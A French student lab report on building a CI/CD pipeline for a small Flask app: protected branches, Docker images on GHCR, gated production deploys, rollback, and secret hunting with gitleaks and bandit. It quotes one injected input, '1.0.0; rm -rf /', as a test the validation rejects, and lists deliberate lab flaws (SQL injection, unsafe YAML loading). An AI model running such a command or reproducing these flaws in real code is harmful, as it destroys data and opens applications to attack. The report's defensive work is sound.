# Rapport de TP – CI/CD M1

Nom(s) : PAGEOT Nicolas
Dépôt : https://github.com/skyx95100-pixel/vincitasks
Groupe 3 : Nicolas P; Nicolas C; Antoine

## Jour 1 – Contrôle des changements et premier pipeline

- Règles de protection choisies et justification :
  - Restrict deletions et Block force pushes : Car on ne veux pas pouvoir modifier la branche 'main' directement, on doist faire ceci par pull request (merge request sur gitlab)
  - Require a pull request before merging : 1 approbation : je l'ai laisser a 0 pour cette matinée car étant solo, je pourrais pas auto-approuver mon propre code, en équipe il est important de mettre au moin un approval.
  - Dismiss stale pull request approvals when new commits are pushed : activé. Si quelqu'un approuve ma PR et que je pousse un nouveau commit après, l'approbation est annulée. Sinon je pourrais faire valider un code propre, puis ajouter autre chose (une erreur ou du code malveillant) qui serait fusionné sans que personne ne l'ait relu.
  - Require review from Code Owners : comme dis plus haut, pas activer sur cette exercice car TP1A effectuer en solo. donc pas de review
  - Require conversation resolution before merging : activé. On ne peut pas fusionner tant que tous les commentaires de la revue ne sont pas marqués « résolus ». Ça évite d'oublier une remarque d'un relecteur (un bug signalé, une question restée sans réponse) et de fusionner quand même.
  - Liste de contournement (bypass list) : on dois laisser sa vide, car meme le propriétaire du répo par sécuriter ne dois pas pouvoir bypasser les rules
  - .github/CODEOWNERS : permet de dire qui est responsable de quels fichiers. Quand une PR touche ces fichiers, GitHub demande automatiquement la revue de leur propriétaire (avec « Require review from Code Owners », son accord devient obligatoire).
  - .github/pull_request_template.md : modèle pré-rempli à chaque nouvelle PR (quoi, pourquoi, comment tester). Toutes les PR sont décrites de la même façon et le relecteur a les infos dont il a besoin.
- Preuve du refus de push direct (capture) :
  - Voir l'image dans ../preuves/tp1a-refus-de-push-direct-sur-main.png ![tp1a-refus-de-push-direct-sur-main](preuves\tp1a-refus-de-push-direct-sur-main.png)
  - Durée totale de la pipeline : 11s
  - Durée d'installation de pip install : 3s
- Difficultés rencontrées : j'ai mis du temps avant de tilter qu'il fallais activer le "Enforcement status"

## Jour 2 – Build, versionnement et déploiement continu

### TP 2A – Construire et publier l'image

**Étape 1 – Le Dockerfile** (fichier `Dockerfile` + `.dockerignore`)

- Multi-stage : une 1re étape `build` installe les dépendances dans `/install`, l'image finale ne copie que ce dossier. On n'embarque pas les outils d'installation, donc l'image est plus légère.
- Image de base `python:3.12-slim` (la version allégée de Python).
- L'application tourne avec un utilisateur non root (UID 10001) : si quelqu'un exploite une faille, il n'a pas les droits root dans le conteneur.
- Serveur `gunicorn` sur le port 8000.
- `APP_VERSION` est un argument de build recopié dans une variable d'environnement du même nom (c'est ce que `/health` renvoie).
- La base SQLite est écrite dans `/tmp` (`VINCITASKS_DB=/tmp/vincitasks.db`), car l'utilisateur non root ne peut pas écrire partout.
- Un `HEALTHCHECK` appelle `/health`.
- Dans le Dockerfile, `requirements.txt` est copié et installé **avant** le code : si on change juste le code, Docker réutilise les couches en cache.
- `.dockerignore` exclut `.git`, `.venv`, `tests`, `*.db` (et d'autres fichiers inutiles dans l'image).

**Étape 2 – Test en local**

- Build avec `--build-arg APP_VERSION=0.0.1-local`, puis `docker run` et `curl http://localhost:8000/health`.
- Résultat obtenu : `{"status":"ok","version":"0.0.1-local"}` (la version du build est bien renvoyée).
- Capture : ![tp2a-etape2-healthcheck](preuves/tp2a-etape2-healthcheck.png)
- Comparaison des tailles (`docker images`) :


| Image de base                    | Taille      |
| -------------------------------- | ----------- |
| `python:3.12-slim` (multi-stage) | **194 MB**  |
| `python:3.12` (image complète)  | **1,62 GB** |

L'image slim est environ 8 fois plus petite : elle se télécharge plus vite, se déploie plus vite et contient moins de choses attaquables.

**Étape 3 – Publier l'image depuis le pipeline** (`.github/workflows/cd.yml`)

- Se déclenche sur un push dans `main` et sur les tags `v*.*.*`.
- Le job `image` a seulement les permissions `contents: read` et `packages: write` (le minimum).
- Étapes : Buildx, connexion à `ghcr.io` avec le `GITHUB_TOKEN` (aucun secret à écrire en clair), calcul des tags avec `docker/metadata-action` (`sha` + `semver`), puis build et push avec `docker/build-push-action`, en passant `APP_VERSION`.
- Le cache de build est activé (`cache-from: type=gha` et `cache-to: type=gha,mode=max`).
- Fusion faite via une PR (la CI est passée).
- Preuve que **chaque fusion dans `main` produit une image** : après la fusion de la PR #15 (commit `0c94f06`), GHCR contient l'image `sha-0c94f06` avec son digest `sha256:2b1fdcea…a551fe`. Le tag `sha-xxxxxxx` permet de retrouver le commit exact d'où vient l'image.
  ![tp2a-etape3-image-sha-ghcr](preuves/tp2a-etape3-image-sha-ghcr.png)

**Étape 4 – Première version**

- Tag Git `v1.0.0` poussé. Dans GitHub › Packages › `vincitasks`, on voit les tags `1.0.0`, `sha-531eff7` et `latest`. Le package est en **public**.
- Capture : ![tp2a-etapelast-tag](preuves/tp2a-etapelast-tag.png)
- Digest de l'image 1.0.0 :
  `sha256:ff31968c05b2c545684d5470f5384db674a3fe81c238d77995f910f16cd93c80`
- **Tag vs digest** : un tag (`1.0.0`, `latest`) est une étiquette qu'on peut déplacer : quelqu'un peut repousser une autre image avec le même tag. Un digest est l'empreinte (sha256) du contenu exact de l'image : si le contenu change, le digest change, donc il désigne toujours la même image.

### TP 2B – Déploiement continu en recette et en production

**Étape 5 – Les environnements** (Settings › Environments)


| Environnement | Protection                                                                        | Branches / tags autorisés |
| ------------- | --------------------------------------------------------------------------------- | -------------------------- |
| `recette`     | aucune                                                                            | `main` et tags `v*`        |
| `production`  | reviewer obligatoire :`atu0601` (mon binôme) + « Prevent self-review » activé | `main` et tags `v*`        |

- « Prevent self-review » : celui qui lance le déploiement ne peut pas l'approuver lui-même, il faut une 2e personne.
- Capture : ![tp2b-etape5-environnements](preuves/tp2b-etape5-environnements.png)

**Étape 6 – Les jobs de déploiement**

- `.gitattributes` avec `*.sh text eol=lf` : sans ça, sous Windows les scripts passent en CRLF et plantent sur le runner Linux.
- `scripts/deploy.sh` : supprime l'ancien conteneur puis lance le nouveau (`docker run`) sur le port 8000.
- `scripts/smoke-test.sh` : appelle `/health` jusqu'à 20 fois (toutes les 2 s) et vérifie que la **version** renvoyée est celle attendue.
- Le job `image` expose 2 sorties : la `version` et la référence immuable `ghcr.io/<depot>@<digest>`.
- `deploy-recette` (`needs: image`, `environment: recette`, `packages: read`) : connexion à GHCR, déploiement **par digest**, test de fumée.
- `deploy-production` (`needs: [image, deploy-recette]`, `environment: production`) : pareil, puis écrit un résumé (image, version, commit, auteur) dans `$GITHUB_STEP_SUMMARY`.
- Le déploiement se fait sur le runner GitHub (pas de vrai serveur dans ce TP).

**Étape 7 – Dérouler le processus complet** (PR #10 fusionnée, run CD n°3)

- `image` (30 s) → `deploy-recette` (18 s, automatique) → `deploy-production` **en attente d'approbation**.
- Le run est resté « Waiting » environ 25 minutes : c'est le temps d'attendre l'approbation, pas un déploiement lent.
- `atu0601` a approuvé, puis `deploy-production` s'est exécuté en 11 s (test de fumée réussi).
- **Limite du TP : pas de vrai serveur.** Les « environnements » recette et production sont simulés : le conteneur est lancé sur le runner GitHub, puis il disparaît à la fin du job. Le test de fumée vérifie donc que l'image démarre et répond avec la bonne version, mais il ne teste pas un vrai serveur de recette ou de production (réseau, données, configuration réels).
- **Le 1er `curl` échoue, puis le test réussit.** Dans les logs on voit `curl: (56) Recv failure: Connection reset by peer` : le conteneur vient d'être lancé et gunicorn n'écoute pas encore. Le script réessaie 2 secondes plus tard (jusqu'à 20 fois) et `/health` renvoie la bonne version (`sha-f9cf3a1`). Le test de fumée est donc bien passé.
- Capture de l'attente d'approbation : ![tp2b-etape7-attente-approbation](preuves/tp2b-etape7-attente-approbation.png)
- Capture juste après l'approbation (production en cours) : ![tp2b-etape7-production-en-cours](preuves/tp2b-etape7-production-en-cours.png)
- Capture du résumé de déploiement (pris sur le run du tag v1.1.0, même job `deploy-production`) : on y voit l'image déployée **par digest** (`@sha256:fc3169…`), la version `1.1.0`, le commit `8f3b6e8…` et l'auteur. C'est la traçabilité : on sait exactement quoi, quelle version, depuis quel commit et par qui.
  ![tp2b-etape7-resume-deploiement](preuves/tp2b-etape7-resume-deploiement.png)

### TP 2C – Release versionnée et retour arrière

> Légende : X = action à faire à la main - O = déjà fait

**Étape 8 – Release automatique**

L'idée : quand je pousse un tag `vX.Y.Z`, le pipeline construit l'image, la déploie en recette puis en production (après approbation), et **à la fin** il crée tout seul une release GitHub avec les notes de version. Plus besoin de rédiger la release à la main.

Ce que j'ai ajouté dans `cd.yml` (job `release`) :
- O `needs: deploy-production` : pas de release si la production a échoué. On ne publie que ce qui tourne vraiment.
- O `if: startsWith(github.ref, 'refs/tags/v')` : sur un simple push dans `main`, le job est ignoré. Il ne tourne que pour un tag de version.
- O `permissions: contents: write` : c'est le **seul** job qui a le droit d'écrire dans le dépôt (pour créer la release). Les autres restent en lecture.
- O `gh release create "$GITHUB_REF_NAME" --generate-notes --verify-tag` :
  - `--generate-notes` : GitHub écrit les notes à partir des PR fusionnées depuis la version précédente ;
  - `--verify-tag` : refuse de créer la release si le tag n'existe pas (évite une release « fantôme »).
- O PR #13 ouverte avec ce job.

Sous-étapes pour publier v1.1.0 :
1. O Attendre que la CI de la PR #13 passe, puis la fusionner.
2. O Se mettre à jour : `git switch main && git pull`
3. O Créer et pousser le tag :
   ```bash
   git tag -a v1.1.0 -m "Ajout du champ priorité"
   git push origin v1.1.0
   ```
4. O Dans Actions, suivre le run CD du tag : `image` → `deploy-recette` → attente d'approbation → faire approuver par mon binôme → `deploy-production` → `release`.
5. O Vérifier dans **Releases** que `v1.1.0` existe avec ses notes générées.

Ce qui s'est passé :
- Le run CD du tag `v1.1.0` (commit `8f3b6e8`) a fait `image` (39 s) → `deploy-recette` (18 s) → **attente d'approbation** pour la production, avec le job `release` en attente derrière.
  ![tp2c-etape8-cd-v1.1.0-attente-approbation](preuves/tp2c-etape8-cd-v1.1.0-attente-approbation.png)
- Après l'approbation de mon binôme, la production est passée puis le job `release` a créé la release **v1.1.0** tout seul (auteur : `github-actions`). Les notes listent automatiquement les PR fusionnées depuis la 1.0.0 (#10, #11, #12, #13), avec le lien « Full Changelog v1.0.0...v1.1.0 ».
  ![tp2c-etape8-release-v1.1.0](preuves/tp2c-etape8-release-v1.1.0.png)

**Pourquoi c'est un incrément mineur (1.0.0 → 1.1.0) ?**
SemVer = `MAJEUR.MINEUR.CORRECTIF`. La v1.1.0 ajoute le **champ priorité** (fait au jour 1) : c'est une **nouvelle fonctionnalité**, mais elle ne casse rien. Une tâche créée sans priorité reçoit une valeur par défaut, donc les clients qui utilisaient la 1.0.0 continuent de fonctionner sans rien changer.
- Si on avait cassé l'API (champ supprimé, format changé), ce serait un **majeur** (2.0.0).
- Si on avait juste corrigé un bug, ce serait un **correctif** (1.0.1).

**Étape 9 – Workflow de retour arrière** (`.github/workflows/rollback.yml`)

L'idée : si une version pose problème en production, on doit pouvoir remettre une ancienne version **en quelques clics**, sans reconstruire quoi que ce soit, puisque l'ancienne image existe déjà sur GHCR.

Comment il marche, étape par étape :
1. O **Lancement manuel** (`workflow_dispatch`) avec une entrée obligatoire `version` (ex : `1.0.0`).
2. O **Environnement `production`** : le retour arrière attend l'approbation du binôme, comme un déploiement normal. Revenir en arrière modifie la production, donc ça doit aussi être validé.
3. O **Permissions en lecture seule** (`contents: read`, `packages: read`) : on ne fait que tirer une image existante.
4. O **Vérification de la saisie** : la version doit ressembler à `X.Y.Z`. La valeur passe par `env:` et n'est pas collée dans le script, pour éviter qu'une saisie piégée (ex : `1.0.0; rm -rf /`) soit exécutée. Testé en local : `1.0.0` passe, `1.0` et la saisie piégée sont refusés.
5. O **`docker pull ghcr.io/<depot>:<version>`** : si l'image n'existe pas, le job échoue avec un message clair (`L'image … n'existe pas : retour arrière impossible`) et on ne touche pas à ce qui tourne. Testé en local avec `9.9.9` : `not found`.
6. O **Déploiement** avec le même `scripts/deploy.sh` que le déploiement normal.
7. O **Test de fumée** avec la version demandée : `/health` doit renvoyer exactement `1.0.0`.
8. O **Résumé** dans la page du run : image, version restaurée, qui a déclenché.

Sous-étapes à faire :
1. O Committer et pousser `rollback.yml` (il doit être sur `main` pour apparaître dans Actions, car un `workflow_dispatch` n'est visible que s'il est sur la branche par défaut) :
   ```bash
   git switch main && git pull
   git switch -c feat/rollback
   git add .github/workflows/rollback.yml
   git commit -m "feat: workflow de retour arrière"
   git push -u origin feat/rollback
   ```
   puis ouvrir la PR et la fusionner.
2. O Vérifier que **Actions › Rollback production** apparaît avec le bouton « Run workflow ». C'est bien le cas : le formulaire demande la version à restaurer, et on peut choisir la branche `main`.
   ![tp2c-etape10-rollback-run-workflow](preuves/tp2c-etape10-rollback-run-workflow.png)

**Étape 10 – Exercice d'incident**

Scénario : le support déclare la 1.1.0 défectueuse, il faut revenir à la 1.0.0 le plus vite possible.

Sous-étapes :
1. O Noter l'heure de la décision : **09:38** (j'ai noté 09:38:23, le workflow est parti à 09:38:21 d'après GitHub : décision et lancement se sont faits quasiment en même temps).
2. O Actions › **Rollback production** › **Run workflow** › `version` = `1.0.0` › Run.
3. O Le run se met en pause : « production require an approval ». Mon binôme `atu0601` approuve.
   ![tp2c-etape10-rollback-approbation](preuves/tp2c-etape10-rollback-approbation.png)
   Juste après l'approbation, le job passe en « Deploying to production » :
   ![tp2c-etape10-rollback-en-cours](preuves/tp2c-etape10-rollback-en-cours.png)
4. O Le test de fumée passe. Dans les logs :
   ```
   Tentative 1/20 : l'application démarre, nouvel essai dans 2 s...
   Réponse de /health : {"status":"ok","version":"1.0.0"}
   Test de fumée OK (version 1.0.0)
   ```
5. O Résumé « Retour arrière en production » : image `ghcr.io/skyx95100-pixel/vincitasks:1.0.0`, version restaurée `1.0.0`, déclenché par moi, approuvé par `atu0601`.
   ![tp2c-etape10-rollback-resume](preuves/tp2c-etape10-rollback-resume.png)

Résultat (heures relevées dans GitHub Actions, heure de Paris) :

| Moment | Heure |
|---|---|
| Décision + lancement du workflow | 09:38:21 |
| Approbation (le job démarre) | 09:40:03 |
| Image 1.0.0 tirée | 09:40:09 |
| Conteneur relancé | 09:40:11 |
| Test de fumée réussi | 09:40:13 |
| **Temps de restauration total** | **1 min 52 s** |

Détail des 1 min 52 s :
- **1 min 42 s** à attendre l'approbation de mon binôme (≈ 90 % du temps) ;
- **10 s** de travail réel : tirer l'image (3 s), relancer le conteneur (2 s), test de fumée (2 s), le reste c'est la préparation du job.

(GitHub affiche « Total duration 1m 55s » : c'est la durée de tout le run, nettoyage de fin compris.)

Analyse : le retour arrière en lui-même est très rapide (10 s), parce que l'image 1.0.0 existe déjà sur GHCR et qu'on ne reconstruit rien. Ce qui coûte, c'est **l'attente humaine** : presque tout le temps de restauration, c'est attendre que le binôme voie la demande et approuve. Ici il était à côté de moi ; en vrai (la nuit, un week-end), ça pourrait être beaucoup plus long.

Deux idées pour réduire ce temps :
1. **Accélérer l'approbation** : mettre plusieurs reviewers possibles sur l'environnement `production` (une équipe d'astreinte plutôt qu'une seule personne) et les prévenir automatiquement (notification Slack/Teams quand un rollback attend). Le premier disponible valide.
2. **Retour arrière automatique** : si le test de fumée échoue juste après un déploiement en production, le pipeline redéploie tout seul la version précédente (qu'on connaît déjà par son digest). Plus besoin qu'un humain détecte le problème et lance le workflow.

Autres pistes possibles : garder l'image précédente déjà téléchargée sur le serveur (pas de `docker pull` à attendre), ou utiliser un déploiement *blue/green* où l'ancienne version tourne encore à côté et où revenir en arrière consiste juste à rebasculer le trafic.

### Difficultés rencontrées (Jour 2)

- **Message d'erreur `curl: (56) Connection reset by peer` dans le test de fumée.** Au début j'ai cru que le test avait échoué, alors que le run était vert. En fait, juste après `docker run`, l'application n'a pas fini de démarrer : le 1er `curl` échoue, puis le script réessaie 2 secondes plus tard et ça passe. Ce message faisait peur pour rien.
  - Correction dans `scripts/smoke-test.sh` : on cache l'erreur brute de `curl` (`-fs` au lieu de `-fsS`) et on affiche à la place `Tentative N/20 : l'application démarre, nouvel essai dans 2 s...`.
  - Le script affiche aussi la réponse de `/health` (`{"status":"ok","version":"..."}`) et échoue si le statut n'est pas `ok` ou si la version n'est pas la bonne. Avant, on ne voyait pas le « ok » dans les logs, donc on ne pouvait pas être sûr que le test avait vraiment vérifié quelque chose.
- **Pas de vrai serveur de recette / production.** Le déploiement se fait sur le runner GitHub et le conteneur disparaît à la fin du job : on teste que l'image démarre bien, pas un vrai environnement (voir l'étape 7).
- **Attente d'approbation de la production.** Le run est resté « Waiting » environ 25 minutes, le temps que mon binôme approuve. Ce n'est pas une panne, c'est le but de l'environnement protégé, mais ça rallonge le temps de livraison si le reviewer n'est pas disponible.

## Jour 3 – Sécurité dans le pipeline (secrets, SAST, SCA)

### TP 3A – Chasse aux secrets et durcissement

**Étape 1 – Inventaire des secrets**

Outils installés : `gitleaks` 8.30.0 (paquet Fedora, `sudo dnf install gitleaks`) et `bandit`, `pip-audit`, `pre-commit` (dans le `.venv`).

> Remarque : la commande Docker du sujet (`docker run --rm -v "$PWD:/repo" zricethezav/gitleaks:latest git /repo -v`) a renvoyé `fatal: not a git repository` et « 0 commits scanned ». Sur Fedora, SELinux empêche le conteneur de lire le dossier monté (il faudrait ajouter `:Z` au volume : `-v "$PWD:/repo:Z"`). J'ai donc utilisé le binaire installé en local.

Commande lancée à la racine du dépôt (`--redact` masque les secrets dans la sortie, pour ne pas les recopier dans le rapport) :

```bash
gitleaks git -v --redact
```

Résultat : **27 commits analysés, 2 fuites trouvées.**

```
RuleID:      private-key
File:        github
Line:        1
Commit:      c451a5a9a04777acb07c6159e79f0d8a0d279b94
Fingerprint: c451a5a9a04777acb07c6159e79f0d8a0d279b94:github:private-key:1

RuleID:      generic-api-key
File:        app/config.py
Line:        10
Commit:      d4426c06d5fd7f4169555977c07fe8a9a9d0d34e
Fingerprint: d4426c06d5fd7f4169555977c07fe8a9a9d0d34e:app/config.py:generic-api-key:10

INF 27 commits scanned.
WRN leaks found: 2
```

| Fichier et ligne | Règle gitleaks | Vrai secret ou faux positif ? | Justification |
| --- | --- | --- | --- |
| `github` l. 1 (commit `c451a5a`) | `private-key` | **Vrai secret** | C'est une vraie clé privée SSH (`-----BEGIN OPENSSH PRIVATE KEY-----`), générée par erreur dans le dossier du dépôt au Jour 1 et commitée avec `github.pub`. Toute personne qui lit le dépôt peut l'utiliser là où la clé publique est autorisée. |
| `app/config.py` l. 10 (commit `d4426c0`) | `generic-api-key` | **Vrai secret** | `STORAGE_SECRET_ACCESS_KEY` : clé secrète de stockage écrite en dur, longue et aléatoire (entropie 5,1). Valeur fictive du TP, mais le nom et le format sont ceux d'une vraie clé : on la traite comme réelle. |

Secrets présents dans le code mais **non détectés** par gitleaks :

| Fichier et ligne | Valeur | Pourquoi gitleaks ne le voit pas |
| --- | --- | --- |
| `app/config.py` l. 8 | `SECRET_KEY` | La valeur est faite de mots lisibles (`vinci-super-secret-key-2026`) : pas assez « aléatoire » pour la règle générique, qui filtre ce genre de texte pour éviter les faux positifs. C'est pourtant un vrai secret : il sert à signer les sessions Flask. |
| `app/config.py` l. 9 | `STORAGE_ACCESS_KEY_ID` | La règle AWS attend `AKIA` suivi de 16 caractères parmi `A-Z` et `2-7`. Ici la valeur contient `0` et `1`, donc elle ne correspond pas au format. Seule, cette valeur est un identifiant (pas un secret), mais associée à la clé secrète de la ligne 10, elle donne un accès complet. **Attention, ça dépend de la version** : gitleaks 8.24.3 (utilisée par défaut en CI) le détecte (règle `aws-access-token`), la 8.30.0 non (voir étape 4). |

**Comparaison avec bandit** (`bandit -r app wsgi.py`) – alertes `B105` (mot de passe en dur) :

| Fichier et ligne | Alerte bandit | Trouvé par gitleaks ? |
| --- | --- | --- |
| `app/config.py` l. 8 (`SECRET_KEY`) | B105, sévérité Low | Non |
| `app/config.py` l. 10 (`STORAGE_SECRET_ACCESS_KEY`) | B105, sévérité Low | Oui |
| `app/config.py` l. 9 (`STORAGE_ACCESS_KEY_ID`) | aucune | Non |
| `github` (clé privée SSH) | aucune | Oui |

**Les deux outils ne trouvent pas les mêmes choses**, parce qu'ils ne cherchent pas de la même façon :

- **bandit** analyse uniquement le **code Python actuel** des fichiers qu'on lui donne. La règle B105 regarde le **nom de la variable** : si une chaîne est affectée à un nom contenant `secret`, `password`, `token`… il lève une alerte. Il trouve donc `SECRET_KEY` (même si la valeur est simple), mais pas `STORAGE_ACCESS_KEY_ID`, et il ne voit pas le fichier `github` (ce n'est pas du Python, et il n'est pas dans `app/`).
- **gitleaks** analyse **tous les fichiers de tout l'historique Git** (27 commits). Il cherche des **formats connus** (clé privée, clé AWS, jeton GitHub…) et des valeurs **aléatoires** (entropie). Il trouve la clé SSH et la clé secrète, mais pas `SECRET_KEY` (valeur trop lisible).
- Point important : gitleaks trouverait encore ces secrets même après les avoir supprimés du code, car ils restent dans l'historique. bandit, lui, ne les verrait plus.

Conclusion : les deux outils sont **complémentaires**. Aucun des deux seul ne trouve les 4 secrets de `config.py` + la clé SSH.

Les autres alertes bandit ne sont pas des secrets mais des failles de code, à traiter dans la suite du TP :

| Alerte | Fichier et ligne | Problème |
| --- | --- | --- |
| B104 (Medium) | `wsgi.py` l. 6 | `app.run(host="0.0.0.0", debug=True)` : écoute sur toutes les interfaces, avec le mode debug activé. |
| B608 (Medium) | `app/routes.py` l. 70 | Requête SQL construite par concaténation avec `q` : injection SQL possible. |
| B506 (Medium) | `app/routes.py` l. 78 | `yaml.load(..., Loader=yaml.Loader)` sur des données envoyées par l'utilisateur : peut créer des objets Python arbitraires. Il faut utiliser `yaml.safe_load()`. |

Total bandit : 5 alertes (2 Low, 3 Medium, 0 High) sur 111 lignes de code.

**Étape 2 – Procédure de remédiation**

Hypothèse : les secrets trouvés à l'étape 1 sont réels (clé privée SSH `github`, `SECRET_KEY`, `STORAGE_ACCESS_KEY_ID` + `STORAGE_SECRET_ACCESS_KEY`). Le dépôt est sur GitHub : il faut considérer qu'ils ont **déjà été copiés**. Des robots parcourent GitHub en permanence pour récupérer ce type de clé, souvent quelques minutes après le push.

Principe : **d'abord rendre le secret inutilisable, ensuite nettoyer.** Supprimer le secret du code ne protège de rien tant qu'il fonctionne encore.

| Ordre | Action | Pourquoi à ce moment-là |
| --- | --- | --- |
| 1 | **Prévenir** le RSSI et l'équipe, et ouvrir un ticket d'incident (heure de découverte, secrets concernés, commits). | La PSSI (R1) impose une révocation **sous 24 h** : le délai part de la découverte et doit être tracé. |
| 2 | **Révoquer / remplacer chaque secret** : désactiver la clé de stockage et en créer une nouvelle, retirer la clé SSH de GitHub (SSH keys / Deploy keys) et des serveurs (`authorized_keys`), générer une nouvelle `SECRET_KEY`. | C'est la seule action qui bloque vraiment un attaquant. Elle passe avant tout le reste. |
| 3 | **Mettre les nouveaux secrets dans un coffre** (ici : secrets d'environnement GitHub), jamais dans le code, puis redéployer. | Respecte R7. L'application doit continuer de tourner avec les nouvelles valeurs. |
| 4 | **Vérifier qu'il n'y a pas eu d'usage frauduleux** (détail ci-dessous), sur la période entre le 1er commit du secret et sa révocation. | On sait alors si c'est une simple fuite ou une vraie compromission. |
| 5 | **Retirer les secrets du code** (`os.environ.get(...)`, étape 3) et **ajouter les protections** : gitleaks en CI et en pre-commit, push protection GitHub (étape 4). | On corrige la cause pour que ça ne se reproduise pas. |
| 6 | **Décider pour l'historique Git** (voir plus bas) et **clôturer l'incident** : rapport au RSSI avec chronologie, impact et actions. | La preuve est conservée (R10). |

**Qui prévenir :**
- le **RSSI** : obligatoire d'après la PSSI ; c'est lui qui valide une éventuelle dérogation (R8) ;
- l'**équipe** (mon binôme `atu0601`, Nicolas C, Antoine) : ils doivent mettre à jour leurs secrets locaux et ne pas réutiliser les anciennes valeurs ;
- le **responsable du compte de stockage** (ou le support du fournisseur) pour la révocation et l'accès aux journaux ;
- le **DPO** s'il y a eu un accès à des données personnelles : la CNIL doit alors être notifiée sous 72 h (RGPD).

**Comment vérifier qu'aucun usage frauduleux n'a eu lieu :**
- **Clé de stockage** : consulter les journaux d'accès du fournisseur (équivalent d'AWS CloudTrail), filtrés sur l'ID de la clé exposée (`STORAGE_ACCESS_KEY_ID`). On cherche des adresses IP inconnues, des heures anormales, des téléchargements ou suppressions de fichiers, la création de nouvelles clés ou de nouvelles ressources (minage de cryptomonnaie, par exemple), et une hausse de la facture.
- **Clé SSH** : sur GitHub, la page des clés SSH / Deploy keys affiche la date de dernière utilisation ; le journal de sécurité du compte (Settings › Security log) liste les push et les connexions. Sur les serveurs : journaux de connexion SSH (`journalctl -u sshd`, `last`).
- **`SECRET_KEY`** : avec cette clé, on peut fabriquer de faux cookies de session Flask et se faire passer pour n'importe quel utilisateur. Le changement de clé invalide toutes les sessions. On cherche dans les journaux de l'application des actions inhabituelles (modifications ou suppressions massives de tâches, accès depuis des IP inconnues).
- **Dépôt GitHub** : vérifier les forks et les clones récents (onglet Insights › Traffic) pour savoir qui a pu récupérer le code.

**Faut-il réécrire l'historique Git ?** (`git filter-repo` ou BFG pour supprimer les fichiers/valeurs de tous les commits, puis `git push --force`)

| | |
| --- | --- |
| **Avantages** | Les secrets n'apparaissent plus dans les nouveaux clones ni dans l'historique, ce qui correspond à la lettre de R1 (« ni dans l'historique »). gitleaks arrête de les signaler, sans avoir besoin de `.gitleaksignore`. Moins de risque si un secret a été oublié lors de la révocation. |
| **Risques** | Tous les identifiants de commit (SHA) changent à partir du premier commit modifié. Il faut désactiver temporairement la protection de `main` pour forcer le push (justement ce qu'on a interdit au Jour 1). Les clones de l'équipe et les PR ouvertes ne correspondent plus. Les tags `v1.0.0` / `v1.1.0` et les images `sha-xxxxxxx` sur GHCR pointent vers des commits qui n'existent plus : on perd la **traçabilité** entre image et code. |
| **Ce que ça ne résout pas** | Le secret **a déjà fuité** : il reste dans les clones et forks existants, dans les caches de GitHub (les anciens commits restent accessibles par leur SHA tant que GitHub ne les a pas purgés, ce qui demande de contacter le support), et chez quiconque l'a déjà copié. Réécrire l'historique ne révoque rien : **seule la révocation protège.** |

**Décision de l'équipe :** on révoque tous les secrets (obligatoire) mais on **ne réécrit pas l'historique**. Une fois révoqués, les anciens secrets ne valent plus rien, et la réécriture casserait la traçabilité de nos versions publiées pour un gain de sécurité nul. Les secrets révoqués sont listés dans `.gitleaksignore` avec leur date de révocation (étape 4). Comme R1 interdit les secrets dans l'historique, cet écart est présenté au RSSI comme une **dérogation justifiée** (R8). On réécrirait l'historique seulement si un secret **ne pouvait pas être révoqué** (par exemple une clé fournie par un partenaire qu'on ne contrôle pas).

**Étape 3 – Externaliser les secrets**

L'idée : le code ne contient plus aucune valeur secrète. Les secrets sont rangés dans GitHub (un coffre, R7) et arrivent dans le conteneur **au moment du déploiement**, par des variables d'environnement.

Le chemin d'un secret : `Settings › Environments › production` → `env:` du job → `scripts/deploy.sh` → `docker run -e` → `os.environ` dans `app/config.py`.

1. O **`app/config.py`** : les 3 valeurs en dur sont remplacées par `os.environ.get("NOM", "")` :
   ```python
   SECRET_KEY = os.environ.get("SECRET_KEY", "")
   STORAGE_ACCESS_KEY_ID = os.environ.get("STORAGE_ACCESS_KEY_ID", "")
   STORAGE_SECRET_ACCESS_KEY = os.environ.get("STORAGE_SECRET_ACCESS_KEY", "")
   ```
   Les anciennes valeurs ne sont **pas** gardées en commentaire : un commentaire est poussé sur GitHub comme le reste du code, et gitleaks le détecterait.
2. O **Secrets d'environnement GitHub** : `SECRET_KEY`, `STORAGE_ACCESS_KEY_ID` et `STORAGE_SECRET_ACCESS_KEY` ajoutés dans `Settings › Environments › production › Add environment secret`. Ce sont des secrets **d'environnement** (pas de dépôt) : seuls les jobs qui ont `environment: production` peuvent les lire, donc **après l'approbation** du binôme.
   ![tp3a-etape3-secrets-environnement](preuves/tp3a-etape3-secrets-environnement.png)
   En faisant la capture, j'ai vu que **« Allow administrators to bypass configured protection rules » était coché** : en tant qu'admin du dépôt, j'aurais pu déployer en production sans l'approbation de mon binôme, ce qui annulait « Prevent self-review » et contredisait R2. Je l'ai décoché. Vérifié avec l'API GitHub : `can_admins_bypass: false`, `prevent_self_review: true`, reviewer obligatoire `atu0601`.
3. O **`.github/workflows/cd.yml`** (job `deploy-production`) et **`.github/workflows/rollback.yml`** : l'étape « Déploiement » reçoit les secrets par `env:` :
   ```yaml
   - name: Déploiement
     env:
       SECRET_KEY: ${{ secrets.SECRET_KEY }}
       STORAGE_ACCESS_KEY_ID: ${{ secrets.STORAGE_ACCESS_KEY_ID }}
       STORAGE_SECRET_ACCESS_KEY: ${{ secrets.STORAGE_SECRET_ACCESS_KEY }}
     run: bash scripts/deploy.sh production "${{ needs.image.outputs.image }}"
   ```
   Le rollback déploie aussi en production : sans ce bloc, une version restaurée démarrerait sans ses secrets.
4. O **`scripts/deploy.sh`** : le conteneur reçoit les secrets avec `-e NOM` (**sans** `=valeur`) :
   ```bash
   docker run -d --name "vincitasks-${ENV_NAME}" -p 8000:8000 \
     -e SECRET_KEY \
     -e STORAGE_ACCESS_KEY_ID \
     -e STORAGE_SECRET_ACCESS_KEY \
     "${IMAGE}"
   ```
   Avec `-e NOM` seul, Docker lit la valeur dans l'environnement du job. La valeur n'apparaît donc jamais dans la ligne de commande ni dans les logs. En recette, ces variables n'existent pas : Docker ignore simplement les `-e`, et le déploiement fonctionne comme avant.
5. O **Vérifications en local** :

   | Vérification | Résultat |
   | --- | --- |
   | `pytest` | **9 tests passent** : les tests n'utilisent pas ces valeurs |
   | `ruff check .` | aucune erreur |
   | `bandit -r app wsgi.py` | plus aucune alerte **B105** (il en restait 2 à l'étape 1) |
   | `gitleaks dir app` | **aucune fuite** dans le code actuel |

   Attention : `gitleaks git` (tout l'historique) trouve toujours les 2 fuites de l'étape 1, car les anciens commits contiennent encore les secrets. C'est le point traité à l'étape 4 (`.gitleaksignore`).

